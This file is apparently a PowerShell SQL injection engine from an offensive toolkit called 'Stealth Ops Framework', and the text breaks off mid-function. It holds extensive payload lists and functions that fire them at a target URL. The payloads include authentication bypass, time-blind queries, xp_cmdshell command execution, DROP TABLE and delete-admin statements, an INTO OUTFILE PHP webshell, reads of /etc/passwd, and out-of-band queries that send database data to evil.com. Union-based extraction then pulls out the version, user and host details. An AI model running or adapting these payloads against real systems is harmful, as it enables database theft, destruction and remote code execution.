#requires -Version 5.1
# STEALTH OPS FRAMEWORK V4.0 - Advanced SQL Injection Engine Module
# Comprehensive SQL injection testing, exploitation, and data extraction

$Script:SQLErrorPatterns = @{
    MySQL = @(
        'SQL syntax.*MySQL', 'Warning.*mysql_.*\(\)', 'MySQLSyntaxErrorException',
        'MySql\.Data\.MySqlClient\.', 'MySqlException',
        'Incorrect syntax near', 'You have an error in your SQL syntax',
        'MYSQL_NUM_ROWS', 'MYSQL_FETCH', 'mysql_fetch_array',
        'Table .* doesn''t exist', 'Unknown column', 'Unknown table',
        'Column count doesn''t match', 'Row .* was cut', 'Duplicate entry',
        'Data truncated', 'Truncated incorrect', 'Division by zero',
        'MySQL result index', 'MySQL client ran out of memory',
        'Commands out of sync', 'Cannot add or update a child row',
        'FOREIGN KEY constraint', 'Cannot delete or update a parent row',
        'MySQL server has gone away', 'Packets out of order'
    )
    MSSQL = @(
        'Microsoft OLE DB', 'Microsoft\.Data\.SqlClient\.', 'System\.Data\.SqlClient\.',
        'SqlException', 'SqlConnection', 'SqlCommand', 'SqlDataReader',
        'Incorrect syntax near', 'Unclosed quotation mark',
        'Incorrect syntax', 'Must declare the scalar variable',
        'Conversion failed when converting', 'String or binary data would be truncated',
        'Cannot insert duplicate key', 'Violation of PRIMARY KEY',
        'Arithmetic overflow error', 'Divide by zero error',
        'Subquery returned more than 1 value', 'Column name .* not valid',
        'Invalid column name', 'Invalid object name', 'Could not find',
        'Server.*not found', 'Login failed for user', 'Cannot open database',
        'A transport-level error', 'The server principal', 'The transaction log'
    )
    PostgreSQL = @(
        'PostgreSQL.*ERROR', 'psql:.*ERROR', 'ERROR:.*PostgreSQL',
        'Npgsql\.', 'NpgsqlException', 'NpgsqlConnection',
        'PG::Error', 'PG::UndefinedTable', 'PG::UndefinedColumn',
        'PG::SyntaxError', 'PG::DuplicateTable',
        'relation .* does not exist', 'column .* does not exist',
        'syntax error at or near', 'function .* does not exist',
        'operator does not exist', 'division by zero.*PostgreSQL',
        'invalid input syntax for type', 'current transaction is aborted',
        'more than one row returned by a subquery', 'did not find a conversion',
        'pg_query\(\)', 'pg_exec\(\)', 'pg_fetch', 'pg_last_error'
    )
    Oracle = @(
        'ORA-[0-9]{5}', 'Oracle.*Driver', 'Oracle\.DataAccess\.Client\.',
        'OracleException', 'OracleConnection', 'OracleCommand',
        'ORA-00001', 'ORA-00017', 'ORA-00018', 'ORA-00060',
        'ORA-00900', 'ORA-00901', 'ORA-00903', 'ORA-00904',
        'ORA-00905', 'ORA-00906', 'ORA-00907', 'ORA-00908',
        'ORA-00909', 'ORA-00910', 'ORA-00911', 'ORA-00913',
        'ORA-00918', 'ORA-00920', 'ORA-00921', 'ORA-00923',
        'ORA-00924', 'ORA-00932', 'ORA-00933', 'ORA-00934',
        'ORA-00936', 'ORA-00937', 'ORA-00942', 'ORA-00947',
        'ORA-00969', 'ORA-00979', 'ORA-00980', 'ORA-01008',
        'ORA-01031', 'ORA-01400', 'ORA-01403', 'ORA-01422',
        'ORA-01427', 'ORA-01476', 'ORA-01555', 'ORA-01722',
        'ORA-01756', 'ORA-01843', 'ORA-01861', 'ORA-01950',
        'ORA-02290', 'ORA-02291', 'ORA-02292', 'ORA-02437',
        'ORA-04091', 'ORA-06502', 'ORA-06512', 'ORA-12704',
        'PL/SQL.*ORA-'
    )
    SQLite = @(
        'SQLite\.Error', 'System\.Data\.SQLite\.', 'SQLiteException',
        'SQL logic error', 'no such table', 'no such column',
        'syntax error.*SQLite', 'unrecognized token', 'SQLITE_ERROR',
        'sqlite3\.', 'sqlite_master', 'table .* has no column'
    )
    Firebird = @('Dynamic SQL Error', 'SQL error code', 'IBUtil32', 'isc_dsql_prepare')
    DB2 = @('DB2 SQL error', 'SQLCODE.*-', 'SQLSTATE.*', 'db2_exec', 'IBM.DB2')
    Sybase = @('Sybase.*Error', 'Sybase\.Data\.AseClient', 'Sybase server message')
    Informix = @('Informix.*Error', 'IfxException', 'Informix database')
}

$Script:ErrorPayloads = @(
    @{payload="'"; db='MySQL,MSSQL,PostgreSQL,Oracle'; desc='Single Quote'}
    @{payload='%27'; db='MySQL,MSSQL,PostgreSQL,Oracle'; desc='URL-Encoded Quote'}
    @{payload='%bf%27'; db='MySQL'; desc='Multibyte Bypass'}
    @{payload='%df%27'; db='MySQL'; desc='GBK Multibyte'}
    @{payload="\"; db='MySQL,MSSQL'; desc='Backslash Escape'}
    @{payload="' OR 1=1-- "; db='MySQL,MSSQL,PostgreSQL'; desc='OR True Comment'}
    @{payload="' OR 1=2-- "; db='MySQL,MSSQL,PostgreSQL'; desc='OR False Comment'}
    @{payload="' AND 1=1-- "; db='MySQL,MSSQL,PostgreSQL'; desc='AND True Comment'}
    @{payload="' AND 1=2-- "; db='MySQL,MSSQL,PostgreSQL'; desc='AND False Comment'}
    @{payload="' OR '1'='1"; db='MySQL,MSSQL,PostgreSQL,Oracle'; desc='OR String True'}
    @{payload="' OR '1'='2"; db='MySQL,MSSQL,PostgreSQL,Oracle'; desc='OR String False'}
    @{payload='\u0022 OR 1=1--'; db='MySQL,MSSQL'; desc='Double Quote OR'}
    @{payload="' OR 1=1#"; db='MySQL'; desc='MySQL Hash Comment'}
    @{payload="1'1"; db='MySQL,MSSQL,PostgreSQL'; desc='Numeric injection'}
    @{payload="' GROUP BY 1,2,3,4,5-- "; db='MySQL,MSSQL'; desc='Group By'}
    @{payload="' HAVING 1=1-- "; db='MySQL,MSSQL'; desc='Having Clause'}
    @{payload="' AND 1=CONVERT(INT,(SELECT @@version))-- "; db='MSSQL'; desc='MSSQL Convert Error'}
    @{payload="' AND 1=CAST((SELECT @@version) AS INT)-- "; db='MSSQL'; desc='MSSQL Cast Error'}
    @{payload="' OR 1=CAST((SELECT VERSION()) AS SIGNAL)-- "; db='MySQL'; desc='MySQL Cast Error'}
    @{payload="' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version)))-- "; db='MySQL'; desc='MySQL ExtractValue'}
    @{payload="' AND UPDATEXML(1,CONCAT(0x7e,(SELECT @@version)),1)-- "; db='MySQL'; desc='MySQL UpdateXML'}
    @{payload="' OR (SELECT COUNT(*) FROM users)>0-- "; db='MySQL,MSSQL,PostgreSQL,Oracle'; desc='Table exists check'}
    @{payload="' UNION SELECT 1,2,3,4,5,6,7,8,9,10-- "; db='MySQL,MSSQL,PostgreSQL,Oracle'; desc='Union 10 columns'}
    @{payload="' AND 1=1 UNION SELECT 1,2,3,4,5-- "; db='MySQL,MSSQL,PostgreSQL,Oracle'; desc='Union with AND'}
    @{payload="' AND (SELECT * FROM users) > 0-- "; db='MySQL'; desc='Subquery error'}
    @{payload="1' AND (SELECT COUNT(*) FROM sysobjects)>0-- "; db='MSSQL'; desc='MSSQL table check'}
    @{payload="1' AND (SELECT COUNT(*) FROM pg_tables)>0-- "; db='PostgreSQL'; desc='PG table check'}
    @{payload="' AND (SELECT COUNT(*) FROM all_tables)>0-- "; db='Oracle'; desc='Oracle table check'}
    @{payload="' AND (SELECT COUNT(*) FROM sqlite_master)>0-- "; db='SQLite'; desc='SQLite table check'}
    @{payload="' AND 1=0 UNION SELECT 1,2,3,4,5-- "; db='MySQL,MSSQL,PostgreSQL,Oracle'; desc='Union False Condition'}
    @{payload="1' AND 1=(SELECT COUNT(*) FROM users WHERE username=''admin'')-- "; db='MySQL,MSSQL,PostgreSQL'; desc='Admin exists check'}
    @{payload="' OR 1=ROW(1,1)::json-- "; db='PostgreSQL'; desc='PG JSON error'}
    @{payload="' AND 1=(SELECT COUNT(*) FROM dual)-- "; db='Oracle'; desc='Oracle Dual check'}
    @{payload="' OR 1=UTL_INADDR.get_host_name(''10.0.0.1'')-- "; db='Oracle'; desc='Oracle UTL_INADDR error'}
    @{payload="1' AND JSON_VALUE(''{}'',''$.a'')=1-- "; db='MSSQL'; desc='MSSQL JSON error'}
)

$Script:AuthBypassPayloads = @(
    @{user="admin'-- "; pass='anything'; desc='Comment bypass'}
    @{user="admin'-- -"; pass='test'; desc='MySQL dash comment'}
    @{user="admin'#"; pass='test'; desc='MySQL hash comment'}
    @{user="admin' OR '1'='1"; pass='anything'; desc='OR string true'}
    @{user="admin' OR '1'='1'-- "; pass='anything'; desc='OR string true comment'}
    @{user="admin' OR 1=1-- "; pass='anything'; desc='OR numeric true'}
    @{user="admin' OR 1=1#"; pass='anything'; desc='OR hash comment'}
    @{user="admin' OR '1'='1' /*"; pass='anything'; desc='OR block comment'}
    @{user="' OR '1'='1"; pass="' OR '1'='1"; desc='OR on both'}
    @{user="' OR 1=1-- "; pass='anything'; desc='OR on user only'}
    @{user='admin'; pass="' OR '1'='1"; desc='OR on password only'}
    @{user='admin'; pass="' OR 1=1-- "; desc='OR numeric on password'}
    @{user="admin'-- "; pass="' OR 1=1-- "; desc='Comment user, OR pass'}
    @{user="admin' OR 1=1 ORDER BY 1-- "; pass='anything'; desc='Order by bypass'}
    @{user="' UNION SELECT 1,'admin','password'-- "; pass='anything'; desc='Union select auth'}
    @{user="admin';--"; pass='anything'; desc='Semicolon comment'}
    @{user='admin"; OR 1=1-- '; pass='anything'; desc='Dbl quote paren bypass'}
    @{user="admin') OR 1=1-- "; pass='anything'; desc='Paren close bypass'}
    @{user='admin")) OR 1=1-- '; pass='anything'; desc='Double paren close'}
    @{user='\" OR \"\"=\"'; pass='\" OR \"\"=\"'; desc='Double quote bypass'}
    @{user="admin'/**/OR/**/1=1-- "; pass='anything'; desc='Comment obfuscation'}
    @{user="ad'min'-- "; pass='anything'; desc='String split bypass'}
    @{user="admin' OR LENGTH(password)>0-- "; pass='anything'; desc='Length check bypass'}
    @{user="admin' OR 1=1 LIMIT 1-- "; pass='anything'; desc='Limit bypass'}
)

$Script:TimePayloads = @(
    @{payload="' OR SLEEP(5)-- "; db='MySQL'; delay=5}
    @{payload="' OR SLEEP(3)-- "; db='MySQL'; delay=3}
    @{payload="' OR SLEEP(2)-- "; db='MySQL'; delay=2}
    @{payload="1' OR SLEEP(5)-- "; db='MySQL'; delay=5}
    @{payload="1' AND SLEEP(5)-- "; db='MySQL'; delay=5}
    @{payload="' AND SLEEP(5)-- "; db='MySQL'; delay=5}
    @{payload="' OR BENCHMARK(5000000,MD5(1))-- "; db='MySQL'; delay=2}
    @{payload="' OR BENCHMARK(10000000,MD5(1))-- "; db='MySQL'; delay=4}
    @{payload="1' OR BENCHMARK(10000000,SHA1(1))-- "; db='MySQL'; delay=4}
    @{payload="' AND BENCHMARK(5000000,MD5(1))-- "; db='MySQL'; delay=2}
    @{payload="' OR BENCHMARK(25000000,MD5(1))-- "; db='MySQL'; delay=5}
    @{payload="'; WAITFOR DELAY '0:0:5'-- "; db='MSSQL'; delay=5}
    @{payload="'; WAITFOR DELAY '0:0:3'-- "; db='MSSQL'; delay=3}
    @{payload="'; WAITFOR DELAY '0:0:2'-- "; db='MSSQL'; delay=2}
    @{payload="1'; WAITFOR DELAY '0:0:5'-- "; db='MSSQL'; delay=5}
    @{payload="1' WAITFOR DELAY '0:0:5'-- "; db='MSSQL'; delay=5}
    @{payload="' AND WAITFOR DELAY '0:0:5'-- "; db='MSSQL'; delay=5}
    @{payload="1' AND WAITFOR DELAY '0:0:5'-- "; db='MSSQL'; delay=5}
    @{payload="' OR pg_sleep(5)-- "; db='PostgreSQL'; delay=5}
    @{payload="' OR pg_sleep(3)-- "; db='PostgreSQL'; delay=3}
    @{payload="1' OR pg_sleep(5)-- "; db='PostgreSQL'; delay=5}
    @{payload="1' AND pg_sleep(5)-- "; db='PostgreSQL'; delay=5}
    @{payload="' AND pg_sleep(5)-- "; db='PostgreSQL'; delay=5}
    @{payload="' OR (SELECT pg_sleep(5))-- "; db='PostgreSQL'; delay=5}
    @{payload="' OR DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- "; db='Oracle'; delay=5}
    @{payload="' OR DBMS_PIPE.RECEIVE_MESSAGE('a',3)-- "; db='Oracle'; delay=3}
    @{payload="1' OR DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- "; db='Oracle'; delay=5}
    @{payload="' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- "; db='Oracle'; delay=5}
    @{payload="' OR UTL_INADDR.GET_HOST_ADDRESS('10.0.0.1')-- "; db='Oracle'; delay=2}
    @{payload="' OR IF(1=1,SLEEP(5),0)-- "; db='MySQL'; delay=5}
    @{payload="' OR IF(1=1,SLEEP(3),0)-- "; db='MySQL'; delay=3}
    @{payload="1' AND IF(1=1,SLEEP(5),0)-- "; db='MySQL'; delay=5}
    @{payload="1' AND IF(1=2,SLEEP(0),0)-- "; db='MySQL'; delay=0}
)

$Script:StackedPayloads = @(
    @{payload="'; SELECT * FROM users-- "; db='MSSQL,PostgreSQL'; desc='Select from users'}
    @{payload="'; DELETE FROM users WHERE username='admin'-- "; db='MSSQL,PostgreSQL'; desc='Delete admin'}
    @{payload="'; DROP TABLE users-- "; db='MSSQL,PostgreSQL'; desc='Drop table'}
    @{payload="'; EXEC xp_cmdshell('whoami')-- "; db='MSSQL'; desc='xp_cmdshell whoami'}
    @{payload="'; EXEC xp_cmdshell('ipconfig')-- "; db='MSSQL'; desc='xp_cmdshell ipconfig'}
    @{payload="'; EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell('whoami')-- "; db='MSSQL'; desc='Enable+exec xp_cmdshell'}
    @{payload="'; EXEC xp_cmdshell('powershell -c whoami')-- "; db='MSSQL'; desc='xp_cmdshell powershell'}
    @{payload=''' INTO OUTFILE ''/tmp/evil.php'' FIELDS TERMINATED BY ''<?php system($_GET["c"]); ?>''-- '; db='MySQL'; desc='INTO OUTFILE webshell'}
    @{payload="'; SELECT LOAD_FILE('/etc/passwd')-- "; db='MySQL'; desc='LOAD_FILE passwd'}
    @{payload="'; SELECT * FROM PG_SHDESCRIPTION-- "; db='PostgreSQL'; desc='PG system table'}
    @{payload="'; COPY users TO '/tmp/exfil.csv'-- "; db='PostgreSQL'; desc='COPY TO file'}
    @{payload="'; SELECT pg_read_file('/etc/passwd')-- "; db='PostgreSQL'; desc='pg_read_file'}
    @{payload="'; SELECT dblink_connect('host=evil.com user=postgres password=pass')-- "; db='PostgreSQL'; desc='dblink connect'}
)

$Script:OOBPayloads = @(
    @{payload="' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT @@version),'.',(SELECT database()),'.evil.com\\foo'))-- "; db='MySQL'; desc='MySQL OOB via LOAD_FILE'}
    @{payload="' INTO OUTFILE '\\\\evil.com\\share\\out.txt'-- "; db='MySQL'; desc='MySQL OOB OUTFILE'}
    @{payload="' OR (SELECT UTL_HTTP.request('http://evil.com/'||(SELECT @@version)) FROM dual)-- "; db='Oracle'; desc='Oracle UTL_HTTP'}
    @{payload="' AND UTL_INADDR.get_host_address((SELECT @@version||'.evil.com'))-- "; db='Oracle'; desc='Oracle OOB DNS'}
    @{payload="' OR UTL_URL.unescape('http://evil.com/'||(SELECT USER FROM dual))-- "; db='Oracle'; desc='Oracle UTL_URL'}
    @{payload="'; EXEC master.dbo.xp_cmdshell 'nslookup '+(SELECT @@version)+'.evil.com'-- "; db='MSSQL'; desc='MSSQL OOB nslookup'}
    @{payload="' OR (SELECT pg_read_file('/etc/hosts'))-- "; db='PostgreSQL'; desc='PG OOB file read'}
    @{payload="' OR (SELECT * FROM dblink('host=evil.com dbname=postgres user=postgres','SELECT version()') AS t(v text))-- "; db='PostgreSQL'; desc='PG dblink exfil'}
    @{payload="' OR (SELECT UTL_HTTP.request('http://evil.com/'||(SELECT banner FROM v`$version WHERE rownum=1)))-- "; db='Oracle'; desc='Oracle OOB UTL_HTTP vers'}
)

function Start-SQLiEngine {
    param(
        [string]$Url,
        [string]$Domain = '',
        [string]$ParamName = '',
        [string]$ParamValue = '',
        [switch]$ErrorBased,
        [switch]$UnionBased,
        [switch]$BooleanBlind,
        [switch]$TimeBlind,
        [switch]$AuthBypass,
        [switch]$StackedQueries,
        [switch]$OutOfBand,
        [switch]$NoSQL,
        [switch]$WAFDetection,
        [switch]$All,
        [switch]$Deep,
        [int]$Threads = 10
    )
    if ([string]::IsNullOrEmpty($Domain) -and [string]::IsNullOrEmpty($Url)) { Write-Log 'Provide -Url or -Domain' 'Red' '!'; return }

    if ([string]::IsNullOrEmpty($Domain) -and $Url) {
        try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' }
    }
    if ([string]::IsNullOrEmpty($Url) -and $Domain) { $Url = "https://$Domain" }
    if (-not $Url.StartsWith('http')) { $Url = "https://$Url" }

    Write-Log '--- STEALTH OPS SQL INJECTION ENGINE v5.1 ---' 'Cyan' '*'
    Write-Log "Target: $Url" 'Cyan' '*'

    $allFindings = New-Object System.Collections.ArrayList
    $runAll = $All -or (-not $ErrorBased -and -not $UnionBased -and -not $BooleanBlind -and -not $TimeBlind -and -not $AuthBypass -and -not $StackedQueries -and -not $OutOfBand -and -not $NoSQL -and -not $WAFDetection)

    if ($WAFDetection -or $runAll) {
        Write-Log 'Checking WAF presence...' 'Cyan' '*'
        $wafResult = Invoke-SQLiWAFDetection -Url $Url -Domain $Domain
        foreach ($f in $wafResult) { $null = $allFindings.Add($f) }
    }
    if ($ErrorBased -or $runAll) {
        Write-Log 'Testing error-based SQL injection...' 'Cyan' '*'
        $ebResult = Invoke-SQLiErrorBased -Url $Url -Domain $Domain -Deep:$Deep
        foreach ($f in $ebResult) { $null = $allFindings.Add($f) }
    }
    if ($UnionBased -or $runAll) {
        Write-Log 'Testing UNION-based SQL injection...' 'Cyan' '*'
        $ubResult = Invoke-SQLiUnionBased -Url $Url -Domain $Domain -Deep:$Deep
        foreach ($f in $ubResult) { $null = $allFindings.Add($f) }
    }
    if ($BooleanBlind -or $runAll) {
        Write-Log 'Testing boolean-based blind SQL injection...' 'Cyan' '*'
        $bbResult = Invoke-SQLiBooleanBlind -Url $Url -Domain $Domain -Deep:$Deep
        foreach ($f in $bbResult) { $null = $allFindings.Add($f) }
    }
    if ($TimeBlind -or $runAll) {
        Write-Log 'Testing time-based blind SQL injection...' 'Cyan' '*'
        $tbResult = Invoke-SQLiTimeBlind -Url $Url -Domain $Domain -Deep:$Deep
        foreach ($f in $tbResult) { $null = $allFindings.Add($f) }
    }
    if ($AuthBypass -or $runAll) {
        Write-Log 'Testing SQLi authentication bypass...' 'Cyan' '*'
        $abResult = Invoke-SQLiAuthBypass -Url $Url -Domain $Domain
        foreach ($f in $abResult) { $null = $allFindings.Add($f) }
    }
    if ($StackedQueries -or $runAll) {
        Write-Log 'Testing stacked queries...' 'Cyan' '*'
        $sqResult = Invoke-SQLiStackedQueries -Url $Url -Domain $Domain
        foreach ($f in $sqResult) { $null = $allFindings.Add($f) }
    }
    if ($OutOfBand -or $runAll) {
        Write-Log 'Testing OOB SQL injection...' 'Cyan' '*'
        $oobResult = Invoke-SQLiOutOfBand -Url $Url -Domain $Domain
        foreach ($f in $oobResult) { $null = $allFindings.Add($f) }
    }
    if ($NoSQL -or $runAll) {
        Write-Log 'Testing NoSQL injection...' 'Cyan' '*'
        $nsResult = Invoke-NoSQLInjection -Url $Url -Domain $Domain
        foreach ($f in $nsResult) { $null = $allFindings.Add($f) }
    }

    Write-Log "SQL injection engine complete. Total findings: $($allFindings.Count)" 'Green' '+'
    return $allFindings.ToArray()
}

function Invoke-SQLiErrorBased {
    param([string]$Url, [string]$Domain = '', [switch]$Deep, [string]$ParamName = '', [string]$ParamValue = '')
    $results = @()
    if ([string]::IsNullOrEmpty($Domain) -and $Url) { try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' } }

    $parsed = try { [System.Uri]$Url } catch { return $results }
    $baseUrl = $Url.Split('?')[0]
    $params = @{}

    if (-not [string]::IsNullOrEmpty($ParamName) -and -not [string]::IsNullOrEmpty($ParamValue)) {
        $params[$ParamName] = $ParamValue
    } elseif ($parsed.Query) {
        ($parsed.Query.TrimStart('?') -split '&') | ForEach-Object {
            $kv = $_ -split '=', 2
            if ($kv.Count -eq 2) { $params[$kv[0]] = [System.Net.WebUtility]::UrlDecode($kv[1]) }
        }
    } else {
        $testParams = @('id','page','cat','product','item','user','username','name','search','query','sort','order','file','dir','mode','section','type','action','msg','lang','ref','pid','tid','gid','sid','cid','uid','blog','news','art','article','view','read','show','detail','listing','get','cmd','exec','run','process','api_key','token','session','auth_id','role_id')
        foreach ($tp in $testParams) { $params[$tp] = '1' }
    }

    Write-Log "Error-based SQLi: Testing $($params.Count) parameter(s)" 'Gray' '*'

    foreach ($pname in $params.Keys) {
        $pval = $params[$pname]

        foreach ($p in $Script:ErrorPayloads) {
            $injected = $pval + $p.payload
            $encoded = [System.Net.WebUtility]::UrlEncode($injected)
            $testUrl = "$baseUrl`?$pname=$encoded"

            try {
                $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 12 -NoCache
                if (-not $resp) { continue }

                $body = if ($resp.Content) { $resp.Content } else { '' }

                $detectedDb = $null
                $matchedPattern = $null
                foreach ($dbType in $Script:SQLErrorPatterns.Keys) {
                    foreach ($pattern in $Script:SQLErrorPatterns[$dbType]) {
                        if ($body -match $pattern) {
                            $detectedDb = $dbType
                            $matchedPattern = $Matches[0]
                            break
                        }
                    }
                    if ($detectedDb) { break }
                }

                if ($detectedDb) {
                    Write-Log "Error-based SQLi! DB: $detectedDb | Param: $pname | Payload: $($p.payload.Trim())" 'Red' '!'
                    $conf = if ($Deep) { 95 } else { 85 }
                    $results += Add-Finding -Type 'SQL Injection (Error-based)' -Severity 'Critical' -Domain $Domain -Url $testUrl -Finding "Error-based SQL injection in parameter '$pname' ($detectedDb)" -Detail "Payload: '$($p.payload.Trim())' triggered error: '$matchedPattern' - Database: $detectedDb" -Recommendation 'Use parameterized queries with prepared statements; validate and sanitize all input; deploy WAF rules to block SQLi patterns; conduct code review of database interaction layer' -Confidence $conf
                    if (-not $Deep) { break }
                }
            } catch {}
        }
    }

    if ($results.Count -eq 0) { Write-Log 'No error-based SQLi detected' 'Gray' '-' }
    return $results
}

function Invoke-SQLiUnionBased {
    param([string]$Url, [string]$Domain = '', [switch]$Deep, [string]$ParamName = '', [string]$ParamValue = '')
    $results = @()
    if ([string]::IsNullOrEmpty($Domain) -and $Url) { try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' } }

    $parsed = try { [System.Uri]$Url } catch { return $results }
    $baseUrl = $Url.Split('?')[0]
    $params = @{}

    if (-not [string]::IsNullOrEmpty($ParamName) -and -not [string]::IsNullOrEmpty($ParamValue)) {
        $params[$ParamName] = $ParamValue
    } elseif ($parsed.Query) {
        ($parsed.Query.TrimStart('?') -split '&') | ForEach-Object {
            $kv = $_ -split '=', 2
            if ($kv.Count -eq 2) { $params[$kv[0]] = [System.Net.WebUtility]::UrlDecode($kv[1]) }
        }
    } else {
        $params['id'] = '1'
    }

    $extractQueries = @(
        @{name='MySQL Version'; func='@@version'; db='MySQL'}
        @{name='MySQL User'; func='user()'; db='MySQL'}
        @{name='MySQL Database'; func='database()'; db='MySQL'}
        @{name='MySQL Hostname'; func='@@hostname'; db='MySQL'}
        @{name='MySQL Datadir'; func='@@datadir'; db='MySQL'}
        @{name='MSSQL Version'; func='@@version'; db='MSSQL'}
        @{name='MSSQL User'; func='CURRENT_USER'; db='MSSQL'}
        @{name='MSSQL Database'; func='DB_NAME()'; db='MSSQL'}
        @{name='MSSQL Servername'; func='@@SERVERNAME'; db='MSSQL'}
        @{name='PostgreSQL Version'; func='version()'; db='PostgreSQL'}
        @{name='PostgreSQL User'; func='current_user'; db='PostgreSQL'}
        @{name='PostgreSQL Database'; func='current_database()'; db='PostgreSQL'}
        @{name='Oracle Version'; func="banner FROM v`$version WHERE rownum=1"; db='Oracle'}
        @{name='Oracle User'; func='user FROM dual'; db='Oracle'}
        @{name='Oracle Database'; func='ora_database_name FROM dual'; db='Oracle'}
    )

    Write-Log "Union-based SQLi: Testing $($params.Count) parameter(s)" 'Gray' '*'

    foreach ($pname in $params.Keys) {
        $pval = $params[$pname]

        $columnCount = 0
        for ($c = 1; $c -le 20; $c++) {
            $orderPayload = "$pval' ORDER BY $c-- "
            $orderUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($orderPayload))"
            try {
                $resp = Invoke-SafeRequest -Uri $orderUrl -Timeout 12 -NoCache
                if (-not $resp) { $columnCount = $c - 1; break }
                $body = if ($resp.Content) { $resp.Content } else { '' }
                $hasError = $false
                foreach ($dbType in $Script:SQLErrorPatterns.Keys) {
                    foreach ($pattern in $Script:SQLErrorPatterns[$dbType]) {
                        if ($body -match $pattern) { $hasError = $true; break }
                    }
                    if ($hasError) { break }
                }
                if (-not $hasError -and $resp.StatusCode -eq 200) { $columnCount = $c }
                else { $columnCount = $c - 1; break }
            } catch { $columnCount = $c - 1; break }
            if ($columnCount -gt 0 -and $c -eq $columnCount) { break }
        }

        if ($columnCount -le 0) {
            $normalUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($pval))"
            try {
                $normalResp = Invoke-SafeRequest -Uri $normalUrl -Timeout 12 -NoCache
                if ($normalResp -and $normalResp.StatusCode -eq 200) {
                    $col1Url = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode("$pval' ORDER BY 1-- "))"
                    $col1Resp = Invoke-SafeRequest -Uri $col1Url -Timeout 12 -NoCache
                    if ($col1Resp -and $col1Resp.StatusCode -eq 200) {
                        for ($c = 1; $c -le 20; $c++) {
                            $testCol = "$pval' ORDER BY $c-- "
                            $testUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($testCol))"
                            $testResp = Invoke-SafeRequest -Uri $testUrl -Timeout 12 -NoCache
                            if (-not $testResp -or $testResp.StatusCode -ne 200) { $columnCount = $c - 1; break }
                            if ($c -eq 20) { $columnCount = 20 }
                        }
                    }
                }
            } catch {}
        }

        if ($columnCount -gt 0) {
            Write-Log "Column count: $columnCount" 'Green' '+'
            $nullTest = "$pval' UNION SELECT $('NULL,' * ($columnCount - 1) + 'NULL')-- "
            $nullUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($nullTest))"
            try {
                $nullResp = Invoke-SafeRequest -Uri $nullUrl -Timeout 12 -NoCache
                if ($nullResp -and $nullResp.Content -notmatch '(?i)(error|syntax|unexpected|union|mismatch|different number|column count)') {
                    Write-Log 'NULL-based UNION working' 'Green' '+'

                    for ($i = 1; $i -le [Math]::Min($columnCount, 5); $i++) {
                        $parts = @(); for ($j = 1; $j -le $columnCount; $j++) { if ($j -eq $i) { $parts += "'INJECTED'" } else { $parts += 'NULL' } }
                        $stringTest = "$pval' UNION SELECT $($parts -join ',')-- "
                        $stringUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($stringTest))"
                        $stringResp = Invoke-SafeRequest -Uri $stringUrl -Timeout 12 -NoCache
                        if ($stringResp -and $stringResp.Content -match 'INJECTED') {
                            Write-Log "String column position: $i" 'Green' '+'
                        }
                    }
                }
            } catch {}
        }

        if ($columnCount -le 0) { $columnCount = 7 }

        $dbTypes = @{}
        $dbTypes['MySQL'] = @('@@version', 'user()', 'database()', '@@hostname', '@@datadir')
        $dbTypes['MSSQL'] = @('@@version', 'CURRENT_USER', 'DB_NAME()', '@@SERVERNAME')
        $dbTypes['PostgreSQL'] = @('version()', 'current_user', 'current_database()')
        $dbTypes['Oracle'] = @("banner FROM v`$version WHERE rownum=1", "user FROM dual", "ora_database_name FROM dual")

        foreach ($dt in $dbTypes.Keys) {
            foreach ($func in $dbTypes[$dt]) {
                $values = @()
                for ($i = 0; $i -lt $columnCount; $i++) {
                    if ($i -eq 0) { $values += $func } else { $values += 'NULL' }
                }
                $exPayload = "$pval' UNION SELECT $($values -join ',')-- "
                $exUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($exPayload))"
                try {
                    $exResp = Invoke-SafeRequest -Uri $exUrl -Timeout 15 -NoCache
                    if ($exResp -and $exResp.Content -and $exResp.Content.Length -gt 100) {
                        $body = $exResp.Content
                        $cleaned = $body -replace '<[^>]+>', ' ' -replace '\s+', ' ' -replace '&[^;]+;', ''
                        $found = $false; $extracted = ''

                        if ($func -match '@@version|version\(\)|version' -and $cleaned -match '(?i)(\d+\.\d+\.\d+.*?(?:Maria|MySQL|PostgreSQL|Microsoft|Oracle|SQL\s*Server))') {
                            $extracted = $Matches[1].Trim(); $found = $true
                        } elseif ($func -match 'user\(\)|CURRENT_USER|current_user|user FROM' -and $cleaned -match '(?i)(root\@|admin|postgres|sa\@|[a-z_]+\@[a-z_]+|[a-z_]{3,30})') {
                            $extracted = $Matches[0].Trim(); $found = $true
                        } elseif ($func -match 'database\(\)|DB_NAME\(\)|current_database\(\)|ora_database_name' -and $cleaned -match '(?i)(information_schema|mysql|performance_schema|public|[a-z_]{3,40})') {
                            $extracted = $Matches[0].Trim(); $found = $true
                        } elseif ($func -match '@@hostname|@@SERVERNAME|@@datadir' -and $cleaned -match '([a-zA-Z0-9_\.\-\\/:]{4,100})') {
                            $extracted = $Matches[0].Trim(); $found = $true
                        }

                        # Check for any recognizable non-null, non-trivial output in body
                        if (-not $found -and $body -notmatch '(?i)(error|exception|warning|syntax)') {
                            $words = $cleaned -split '\s+' | Where-Object { $_.Length -gt 3 -and $_ -notmatch '^\d+$' -and $_ -ne 'NULL' -and $_ -ne 'null' }
                            if ($words) { $extracted = ($words | Select-Object -First 3) -join ' '; $found = $true }
                        }

                        if ($found -and $extracted -and $extracted.Length -gt 2) {
                            Write-Log "UNION extract [$dt/$($func.Trim())]: $extracted" 'Green' '+'
